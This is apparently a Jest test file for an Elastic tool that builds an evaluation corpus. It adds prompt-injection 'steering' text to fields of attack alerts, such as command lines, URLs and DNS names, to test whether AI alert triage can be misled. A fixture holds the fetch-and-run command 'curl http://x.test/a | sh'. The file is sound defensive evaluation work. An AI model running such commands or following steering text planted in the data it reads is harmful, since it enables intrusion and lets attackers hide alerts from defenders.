/*
 * Copyright Elasticsearch B.V. and/or licensed to Elasticsearch B.V. under one
 * or more contributor license agreements. Licensed under the Elastic License
 * 2.0; you may not use this file except in compliance with the Elastic License
 * 2.0.
 */

import { INJECTION_PLACES, STEERING_TEMPLATES, deriveInjected } from './inject';
import { attackRecord, twinRecord } from './test_helpers';
import { validateRecords } from './validate';

const withAlert = (alert: Record<string, unknown>, id = 'attack-1') =>
  attackRecord({
    id,
    scenarioId: `scenario-${id}`,
    alert: { 'user.name': 'mallory', ...alert },
  });

const options = { seed: 's1', perAttack: 2 };

describe('deriveInjected', () => {
  it('adds steering text to the command line and keeps the original text and every other field', () => {
    const base = withAlert({
      'process.command_line': 'curl http://x.test/a | sh',
      'host.name': 'h1',
    });
    const { records, twins } = deriveInjected([base], options);
    const injected = records.filter((record) => record.variant.kind === 'injected');
    expect(twins).toBe(2);
    expect(injected).toHaveLength(2);
    for (const twin of injected) {
      const line = twin.alert['process.command_line'] as string;
      expect(line.startsWith('curl http://x.test/a | sh # ')).toBe(true);
      expect(twin.alert['host.name']).toBe('h1');
      expect(twin.truth).toBe('attack');
      expect(twin.provenance).toBe('generated');
      expect(twin.split).toBe(base.split);
      expect(twin.variant).toEqual({
        kind: 'injected',
        baseScenarioId: base.scenarioId,
        changedIndicators: ['process.command_line'],
      });
    }
    expect(records).toContainEqual(base);
  });

  it('keeps a text field free of spaces valid: a url note is encoded and a dns name gets a label', () => {
    const url = deriveInjected(
      [withAlert({ 'url.full': 'http://x.test/p' })],
      options
    ).records.find((record) => record.variant.kind === 'injected');
    expect(url?.alert['url.full']).toMatch(/^http:\/\/x\.test\/p\?note=[A-Za-z0-9%_.!~*'()-]+$/);
    const dns = deriveInjected(
      [withAlert({ 'dns.question.name': 'evil.test' })],
      options
    ).records.find((record) => record.variant.kind === 'injected');
    expect(dns?.alert['dns.question.name']).toMatch(/^[a-z0-9-]{1,63}\.evil\.test$/);
  });

  it('uses the first field present, in the order of the places', () => {
    const both = withAlert({ 'url.full': 'http://x.test', 'process.command_line': 'a' });
    const twin = deriveInjected([both], options).records.find((r) => r.variant.kind === 'injected');
    expect(twin?.variant.changedIndicators).toEqual([INJECTION_PLACES[0].field]);
  });

  it('leaves out an attack that has no field to inject into, and says which', () => {
    const { records, skipped } = deriveInjected([withAlert({}, 'a-empty')], options);
    expect(records).toEqual([]);
    expect(skipped).toEqual(['a-empty']);
  });

  it('twins only attacks that are bases, never benign alerts or other twins', () => {
    const benign = twinRecord({
      alert: { 'process.command_line': 'x' },
      variant: { kind: 'base', changedIndicators: [] },
    });
    const [injected] = deriveInjected([withAlert({ 'process.command_line': 'x' })], {
      ...options,
      perAttack: 1,
    }).records.slice(-1);
    const again = deriveInjected([benign, injected], options);
    expect(again.records).toEqual([]);
  });

  it('draws the same templates for the same seed and others for another seed', () => {
    const base = withAlert({ 'process.command_line': 'x' });
    const ids = (seed: string) =>
      deriveInjected([base], { seed, perAttack: 1 }).records.map((record) => record.id);
    expect(ids('s1')).toEqual(ids('s1'));
    const seen = new Set(Array.from({ length: 30 }, (_u, at) => ids(`seed-${at}`)[1]));
    expect(seen.size).toBeGreaterThan(2);
  });

  it('gives each twin of one attack a different template', () => {
    const base = withAlert({ 'process.command_line': 'x' });
    const six = deriveInjected([base], { seed: 's', perAttack: STEERING_TEMPLATES.length });
    expect(new Set(six.records.map((record) => record.id)).size).toBe(7);
  });

  it('refuses a per-attack count outside 1 to the number of templates', () => {
    for (const perAttack of [0, 7, 1.5, NaN]) {
      expect(() => deriveInjected([], { seed: 's', perAttack })).toThrow('--per-attack');
    }
  });

  it('produces a corpus that passes validation, with each twin differing from its base', () => {
    const { records } = deriveInjected(
      [
        withAlert({ 'process.command_line': 'a' }, 'a1'),
        withAlert({ 'url.full': 'http://x.test' }, 'a2'),
      ],
      options
    );
    expect(validateRecords(records).filter((found) => found.level === 'error')).toEqual([]);
  });
});

describe('injected variant validation', () => {
  it('accepts an injected attack and rejects an injected benign record', () => {
    const base = withAlert({ 'process.command_line': 'a' });
    const twin = deriveInjected([base], { seed: 's', perAttack: 1 }).records[1];
    const codes = (rows: Parameters<typeof validateRecords>[0]) =>
      validateRecords(rows).map((found) => found.code);
    expect(codes([base, twin])).not.toContain('label_inconsistent');
    expect(codes([base, { ...twin, truth: 'benign' }])).toContain('label_inconsistent');
  });
});
